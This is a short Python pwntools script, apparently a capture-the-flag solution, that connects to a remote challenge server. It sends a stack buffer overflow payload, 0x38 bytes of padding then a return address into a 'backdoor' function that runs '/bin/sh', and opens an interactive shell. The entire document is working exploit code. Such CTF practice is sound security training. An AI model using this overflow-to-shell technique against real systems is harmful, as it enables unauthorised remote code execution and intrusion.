from pwn import *
context(os = 'linux', log_level = 'debug')
p = remote('node4.anna.nssctf.cn', '20929')
# backdoor	.text	0000000000401232	00000017	00000008		R	.	.	.	.	.	B	.	.	.
# .text:000000000040123A                 lea     rdi, command    ; "/bin/sh"
payload = flat(b'a' * (0x30 + 0x8), p64(0x40123A))
p.sendline(payload)
p.interactive()